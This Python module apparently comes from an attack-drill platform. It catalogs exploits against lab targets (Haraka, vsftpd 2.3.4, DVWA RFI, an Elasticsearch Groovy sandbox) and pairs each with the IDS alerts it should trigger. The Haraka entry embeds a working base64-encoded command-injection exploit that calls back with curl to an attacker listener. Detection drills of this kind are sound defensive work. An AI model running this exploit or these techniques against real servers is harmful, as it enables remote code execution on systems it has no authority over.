        'success_criteria': '响应 fields.exp.value 回显 uid=(java 用户)——Groovy 沙箱绕过 RCE（需有样例文档, 由 startup 写入 blog/user 索引；success_judge=uid=, 旧版缺判据时 judge 空恒真假阳性）',
        'expected_alerts': ['DRILL 1:1000104（_search script_fields getRuntime 特征, 9200）'],
        'simulation_steps': '1',
    },
    # CVE-2016-1000282（2026-12-02 C6 新增）：Haraka SMTP attachment 插件命令注入。
    # 靶标镜像 target-haraka:v1 由 C6-1 构建（node:8-slim + Haraka 2.7.0 + bsdtar + tmp 依赖）。
    'ExploitHarakaRce': {
        'action_name': 'ExploitHarakaRce',
        'label': 'Haraka SMTP 命令注入利用',
        'description': 'CVE-2016-1000282 靶标（target-haraka, 25 smtp, Haraka 2.7.0 attachment 插件启用）',
        'exploit_id': 'haraka-rce',
        'cve': ['CVE-2016-1000282'],
        'command_template': 'echo IiIiRXhwbG9pdEhhcmFrYVJjZSDmlLvlh7vkvqfmipXpgJLohJrmnKzvvIjlvIDlj5HniYjvvIzot5HlnKjmlLvlh7voioLngrkgcHl0aG9uM++8iQrnnJ/lrp7mqKHmnb8gPSDmnKzmlofku7YgYmFzZTY0IOWQjueUsSBzZWQg5pu/5o2iIF9fVElQX18g4oaSIOebruaghyBJUO+8jOe7jyBiYXNlNjQgLWQgfCBweXRob24zIOaJp+ihjOOAggrmtYHnqIs6IOi1t+acrOWcsCBIVFRQIOebkeWQrCgxODA4MCkg4oaSIOWPkeeOsOacrOacuumdouWQkeebruagh+eahCBJUCDihpIgTVNGIOWQjOasvuWPjCB6aXAg5oqV6YCSIOKGkgogICAgICBwYXlsb2FkPeebruagh+acuiBjdXJsIOWbnui/niDihpIg55uR5ZCs5pS25Yiw6K+35rGC6KGM5Y6f5qC35omT5Y2w77yIanVkZ2Ug6Z2gIHN0ZG91dCDlh7rnjrAgRFJJTExfUkNFX09L77yJCuS4jeiHquaJk+WNsOagh+iusO+8jOadnOe7neWBh+aIkOWKn++8mzE1cyDnqpflj6PmlLbkuI3liLDlm57ov57ljbPpnZnpu5jpgIDlh7rvvIjlpoLlrp4gRkFJTO+8ieOAggoiIiIKaW1wb3J0IHNtdHBsaWIsIHNvY2tldCwgdGhyZWFkaW5nLCB0aW1lLCB6aXBmaWxlCmZyb20gZW1haWwubWltZS5hcHBsaWNhdGlvbiBpbXBvcnQgTUlNRUFwcGxpY2F0aW9uCmZyb20gZW1haWwubWltZS5tdWx0aXBhcnQgaW1wb3J0IE1JTUVNdWx0aXBhcnQKZnJvbSBlbWFpbC5taW1lLnRleHQgaW1wb3J0IE1JTUVUZXh0CmZyb20gaW8gaW1wb3J0IEJ5dGVzSU8KClRBUkdFVCA9ICdfX1RJUF9fJyAgICAgICAgICAjIHNlZCDljaDkvY0KQ0FMTEJBQ0tfUE9SVCA9IDE4MDgwCldBSVRfU0VDT05EUyA9IDE1CgoKZGVmIGJ1aWxkX3ppcChjbWQpOgogICAgZGVmIG1rKGVudHJpZXMpOgogICAgICAgIGIgPSBCeXRlc0lPKCkKICAgICAgICB6ZiA9IHppcGZpbGUuWmlwRmlsZShiLCAnYScsIHppcGZpbGUuWklQX0RFRkxBVEVELCBGYWxzZSkKICAgICAgICBmb3IgbmFtZSwgZGF0YSBpbiBlbnRyaWVzOgogICAgICAgICAgICB6Zi53cml0ZXN0cihuYW1lLCBkYXRhKQogICAgICAgIGZvciB6IGluIHpmLmZpbGVsaXN0OgogICAgICAgICAgICB6LmNyZWF0ZV9zeXN0ZW0gPSAwCiAgICAgICAgemYuY2xvc2UoKQogICAgICAgIHJldHVybiBiLmdldHZhbHVlKCkKICAgIGlubmVyID0gbWsoWygnaGFyYWtpcmkudHh0JywgJ2xvcmVtIGlwc3VtIGRvbG9yIHNpdCBhbWV0JyldKQogICAgcmV0dXJuIG1rKFsoJ2EiOyVzO2VjaG8gImEuemlwJyAlIGNtZCwgaW5uZXIpXSkKCgpjbGFzcyBMaXN0ZW5lcih0aHJlYWRpbmcuVGhyZWFkKToKICAgIGRhZW1vbiA9IFRydWUKCiAgICBkZWYgcnVuKHNlbGYpOgogICAgICAgIHNydiA9IHNvY2tldC5zb2NrZXQoKQogICAgICAgIHNydi5zZXRzb2Nrb3B0KHNvY2tldC5TT0xfU09DS0VULCBzb2NrZXQuU09fUkVVU0VBRERSLCAxKQogICAgICAgIHNydi5iaW5kKCgnMC4wLjAuMCcsIENBTExCQUNLX1BPUlQpKQogICAgICAgIHNydi5saXN0ZW4oNCkKICAgICAgICBzcnYuc2V0dGltZW91dChXQUlUX1NFQ09ORFMgKyAzMCkgICMg6KaG55uW5pyN5Yqh56uvIGJzZHRhciAzMHMg5aSE55CG56qX5Y+j77yINDUwIOaZmuWIsOaXtuebkeWQrOS7jea0u+edgO+8iQogICAgICAgIHdoaWxlIFRydWU6CiAgICAgICAgICAgIHRyeToKICAgICAgICAgICAgICAgIGNvbm4sIF8gPSBzcnYuYWNjZXB0KCkKICAgICAgICAgICAgZXhjZXB0IHNvY2tldC50aW1lb3V0OgogICAgICAgICAgICAgICAgcmV0dXJuCiAgICAgICAgICAgIGV4Y2VwdCBPU0Vycm9yOgogICAgICAgICAgICAgICAgcmV0dXJuCiAgICAgICAgICAgIGNvbm4uc2V0dGltZW91dCgzKQogICAgICAgICAgICB0cnk6CiAgICAgICAgICAgICAgICByZXEgPSBjb25uLnJlY3YoMjA0OCkuZGVjb2RlKCd1dGYtOCcsICdyZXBsYWNlJykuc3BsaXQoJ1xyXG4nKVswXQogICAgICAgICAgICAgICAgaWYgcmVxOgogICAgICAgICAgICAgICAgICAgIHByaW50KHJlcSkKICAgICAgICAgICAgICAgICAgICByZXR1cm4gICMg5pS25Yiw5Zue6L+e5qCH6K6w5Y2z5pS25belCiAgICAgICAgICAgIGV4Y2VwdCBFeGNlcHRpb246CiAgICAgICAgICAgICAgICBwYXNzCiAgICAgICAgICAgIGZpbmFsbHk6CiAgICAgICAgICAgICAgICB0cnk6CiAgICAgICAgICAgICAgICAgICAgY29ubi5jbG9zZSgpCiAgICAgICAgICAgICAgICBleGNlcHQgRXhjZXB0aW9uOgogICAgICAgICAgICAgICAgICAgIHBhc3MKCgpkZWYgbG9jYWxfaXBfdG93YXJkKGRzdCk6CiAgICBzID0gc29ja2V0LnNvY2tldCgpCiAgICB0cnk6CiAgICAgICAgcy5jb25uZWN0KChkc3QsIDI1KSkKICAgICAgICByZXR1cm4gcy5nZXRzb2NrbmFtZSgpWzBdCiAgICBmaW5hbGx5OgogICAgICAgIHMuY2xvc2UoKQoKCmRlZiBtYWluKCk6CiAgICBsaXAgPSBsb2NhbF9pcF90b3dhcmQoVEFSR0VUKQogICAgcGF5bG9hZCA9ICdjdXJsIC1zIC0tbWF4LXRpbWUgMTAgaHR0cDovLyVzOiVkL0RSSUxMX1JDRV9PSycgJSAobGlwLCBDQUxMQkFDS19QT1JUKQogICAgTGlzdGVuZXIoKS5zdGFydCgpCgogICAgbXNnID0gTUlNRU11bHRpcGFydCgpCiAgICBtc2dbJ1N1YmplY3QnXSA9ICdoYXJha2lyaScKICAgIG1zZ1snRnJvbSddID0gJ2Zvb0BleGFtcGxlLmNvbScKICAgIG1zZ1snVG8nXSA9ICdhZG1pbkBsb2NhbGhvc3QnCiAgICBtc2cuYXR0YWNoKE1JTUVUZXh0KCdoYXJha2lyaScpKQogICAgcGFydCA9IE1JTUVBcHBsaWNhdGlvbihidWlsZF96aXAocGF5bG9hZCksIE5hbWU9J2hhcmFraXJpLnppcCcpCiAgICBwYXJ0WydDb250ZW50LURpc3Bvc2l0aW9uJ10gPSAnYXR0YWNobWVudDsgZmlsZW5hbWU9ImhhcmFraXJpLnppcCInCiAgICBtc2cuYXR0YWNoKHBhcnQpCgogICAgcyA9IHNtdHBsaWIuU01UUChUQVJHRVQsIDI1LCB0aW1lb3V0PTIwKQogICAgdHJ5OgogICAgICAgIHMuc2VuZG1haWwoJ2Zvb0BleGFtcGxlLmNvbScsIFsnYWRtaW5AbG9jYWxob3N0J10sIG1zZy5hc19zdHJpbmcoKSkKICAgICAgICBwcmludCgnWypdIG1haWwgYWNjZXB0ZWQgKDI1MCknKQogICAgZXhjZXB0IHNtdHBsaWIuU01UUERhdGFFcnJvciBhcyBlcnI6CiAgICAgICAgcHJpbnQoJ1sqXSBzbXRwICVzOiAlcycgJSAoZXJyLnNtdHBfY29kZSwgKGVyci5zbXRwX2Vycm9yIG9yIGInJylbOjEyMF0pKQogICAgZmluYWxseToKICAgICAgICB0cnk6CiAgICAgICAgICAgIHMucXVpdCgpCiAgICAgICAgZXhjZXB0IEV4Y2VwdGlvbjoKICAgICAgICAgICAgcGFzcwogICAgdGltZS5zbGVlcChXQUlUX1NFQ09ORFMpCgoKaWYgX19uYW1lX18gPT0gJ19fbWFpbl9fJzoKICAgIG1haW4oKQo= | base64 -d | sed "s/__TIP__/{target_ip}/g" | python3 -',
        'success_criteria': '攻击侧监听(18080)收到靶机回连 GET /DRILL_RCE_OK——attachment 插件把 ZIP 条目名 a";<cmd>;echo "a.zip 拼进 bsdtar 命令执行（盲打，450 仅为触发信号）',
        'expected_alerts': [
            'DRILL 1:1000110（靶机回连标记 DRILL_RCE_OK，主检测）',
            'DRILL 1:1000111（SMTP 附件 harakiri.zip 预利用启发式）',
        ],
        'simulation_steps': '1',
    },
    # CVE-2011-2523（2026-12-03 C7 新增）：vsftpd 2.3.4 后门——用户名 ':)' 触发 6200 root shell，序列与 MSF/nmap 同款。
    'ExploitVsftpdBackdoor': {
        'action_name': 'ExploitVsftpdBackdoor',
        'label': 'vsftpd 2.3.4 后门利用',
        'description': 'CVE-2011-2523 靶标（target-vsftpd, 21 ftp, vsftpd 2.3.4 带原版后门）',
        'exploit_id': 'vsftpd-234-backdoor',
        'cve': ['CVE-2011-2523'],
        'success_criteria': '6200 端口 shell 返回 uid=0(root)——USER 含 ":)" + PASS 触发 vsf_sysutil_extra 绑 6200（与 MSF vsftpd_234_backdoor / nmap ftp-vsftpd-backdoor.nse 同序列）',
        'expected_alerts': [
            'DRILL 1:1000112（FTP USER 命令 ":)" 触发特征, 21 端口, 主检测）',
            'DRILL 1:1000113（6200 后门通道建立特征）',
        ],
        'simulation_steps': '1',
    },
    # 文件包含 RFI（2026-12-03 C8 新增）：DVWA fi 缺陷形态（page 参数未过滤 include）——攻击侧托管 shell.txt，system 输出同步回显。
    'ExploitDvwaRfi': {
        'action_name': 'ExploitDvwaRfi',
        'label': '文件包含 RFI 利用',
        'description': 'RFI 靶标（target-dvwa-fi, 80 http, /fi/index.php page 参数 include，allow_url_include=On）',
        'exploit_id': 'dvwa-rfi',
        'cve': [],
        'success_criteria': 'HTTP 响应回显 uid=（www-data 权限）——攻击侧托管 shell.txt 被靶标 include 执行 system([cmd])',
        'expected_alerts': [
            'DRILL 1:1000114（RFI 请求特征 page=http, 80 端口, 主检测）',
            'DRILL 1:1000115（靶机回拉托管文件特征）',
        ],
        'simulation_steps': '1',
    },
}


class ActionMapping(BaseModel):
    model_config = ConfigDict(extra='forbid', str_strip_whitespace=True)
    action_name: str = Field(pattern=r'^[A-Za-z][A-Za-z0-9_.-]{0,63}$')
    label: str = Field(min_length=1, max_length=64)
    description: str = Field(default='', max_length=400)


def catalog():
    record = repo.read(COLLECTION, CATALOG)
    if record is None:
        defaults = {
            'revision': 3,
            'reference_seeded': True,
            'exploit_seeded': True,
            'exploit_split_v2': True,
            'items': {
                'HttpServiceCheck': {
                    'action_name': 'HttpServiceCheck',
                    'label': 'HTTP 服务验证',
                    'description': '检查拓扑中已标记的 HTTP 目标服务。',
                },
            },
        }
        _add_reference_entries(defaults)
        return defaults
    # 引擎字段（CYBORG_ENTRIES）与 exploit 条目同理：代码是唯一权威来源，随版本无条件刷新
    # （非落库——catalog 读路径直补，存量库零迁移；2026-11-30）
    refreshed = False
    for name, fields in CYBORG_ENTRIES.items():
        entry = record['items'].get(name)
        if entry is None:
            record['items'][name] = {'action_name': name, **fields}
            refreshed = True
        elif any(entry.get(k) != v for k, v in fields.items()):
            entry.update(dict(fields))
            refreshed = True
    # 2026-12-03 口径拆分（用户定稿）：exploit 选择器不再混入动作字典——
    # 字典只保留九动作+legacy；exploit_id 改由靶标清单发布（services.exploit_id）
    stale = [
        n
        for n, e in record['items'].items()
        if n not in CYBORG_ENTRIES and n not in REFERENCE_ACTIONS and n.startswith('Exploit')
    ]
    pending_split = bool(stale) or not record.get('exploit_split_v2')
    if (
        record.get('reference_seeded')
        and record.get('exploit_seeded')
        and not refreshed
        and not pending_split
    ):
        return record
    with repo.transaction():
        record = repo.read(COLLECTION, CATALOG)
        migrated = False
        if pending_split:
            for n in [
                n
                for n in record['items']
                if n not in CYBORG_ENTRIES
                and n not in REFERENCE_ACTIONS
                and n.startswith('Exploit')
            ]:
                record['items'].pop(n, None)
            record['exploit_split_v2'] = True
            migrated = True
        if not record.get('reference_seeded'):
            _add_reference_entries(record)
            record['reference_seeded'] = True
            migrated = True
        if not record.get('exploit_seeded'):
            record['exploit_seeded'] = True
            migrated = True
        if migrated:
            _save(record)  # 一次迁移统一涨一版（_save 内 revision += 1）
    return record


def _add_reference_entries(record):
    for name, (label, steps) in REFERENCE_ACTIONS.items():
        entry = record['items'].setdefault(
            name, {'action_name': name, 'label': label, 'description': ''}
        )
        entry['simulation_steps'] = steps
        # 动作执行引擎（2026-11-30）：九条目从文档对照态激活——代码侧固定字段覆盖合并
        fields = CYBORG_ENTRIES.get(name)
        if fields:
            entry.update(dict(fields))
            entry.pop('doc_reference_only', None)


def _add_exploit_entries(record):
    """CSLE exploit 条目随代码版本刷新（字典只读，代码是唯一权威来源）。"""
    for name, entry in CSLE_EXPLOIT_ENTRIES.items():
        merged = dict(entry)
        merged.update(CSLE_MACHINE.get(name, {}))
        record['items'][name] = merged


def _entry(mapping, previous=None):
    payload = mapping.model_dump()
    reference = REFERENCE_ACTIONS.get(mapping.action_name)
    steps = reference[1] if reference else (previous or {}).get('simulation_steps')
    if steps:
        payload['simulation_steps'] = steps
    return payload


def dictionary_version(record):
    return f'validation/{record["revision"]}'


def entry_for(record, action_name):
    """动作名 → 可执行条目（含 command_template）或 None（未配置/文档对照态）。
    ExploitRemoteService 按 params.exploit_id 路由到 ExploitCsle* 内部选择器；
    词表固定原则：接口只见九名，选择器条目不外露。"""
    entry = record['items'].get(action_name)
    if not entry:
        return None
    merged = dict(entry)
    if action_name == 'ExploitRemoteService':
        # 动态路由条目：模板空是常态，可执行性由受理层 route_exploit 校验（2026-11-30）
        exploit_id = (merged.get('exploit_id') or '').strip()
        return merged, exploit_id
    if not merged.get('command_template') and not merged.get('judge_hook'):
        # 钩子驱动条目（PrivilegeEscalate 等）模板可空——执行体在引擎钩子里
        return None
    return merged, None


def route_exploit(record=None, exploit_id=None):
    """exploit_id → 内部选择器条目（无则 None）。
    2026-12-03 口径拆分：选择器不再进动作字典——执行字典就在本模块
    （CSLE_EXPLOIT_ENTRIES + CSLE_MACHINE 覆盖合并），与 catalog items 解耦。"""
    if not exploit_id:
        return None
    for name, entry in CSLE_EXPLOIT_ENTRIES.items():
        if entry.get('exploit_id') == exploit_id:
            merged = dict(entry)
            merged.update(CSLE_MACHINE.get(name, {}))
            return merged if merged.get('command_template') else None
    return None


def exploit_id_for_cves(cves):
    """按 CVE 找 exploit_id（靶标清单发布用）：清单服务条目的 cve 与选择器 cve 求交。"""
    have = {c for c in (cves or []) if isinstance(c, str) and c.strip()}
    if not have:
        return None
    for entry in CSLE_EXPLOIT_ENTRIES.values():
        if have & set(entry.get('cve') or []):
            return entry.get('exploit_id')
    return None


def _save(record):
    record['revision'] += 1
    repo.put(COLLECTION, CATALOG, record)


@router.get('')
def list_mappings():
    record = catalog()
    items = sorted(record['items'].values(), key=lambda item: item['action_name'].casefold())
    return {'data': {'dictionary_version': dictionary_version(record), 'items': items}}


@router.post('', status_code=201)
def create_mapping(mapping: ActionMapping):
    # 动作映射编辑已关闭（字典只读）：IF-01 受理语义依赖稳定的字典版本，线上不接受运行期增删
    raise HTTPException(403, '动作映射编辑已关闭（字典只读）')


@router.put('/{action_name}')
def update_mapping(action_name: str, mapping: ActionMapping):
    # 动作映射编辑已关闭（字典只读）：IF-01 受理语义依赖稳定的字典版本，线上不接受运行期增删
    raise HTTPException(403, '动作映射编辑已关闭（字典只读）')


@router.delete('/{action_name}')
def delete_mapping(action_name: str):
    # 动作映射编辑已关闭（字典只读）：IF-01 受理语义依赖稳定的字典版本，线上不接受运行期增删
    raise HTTPException(403, '动作映射编辑已关闭（字典只读）')
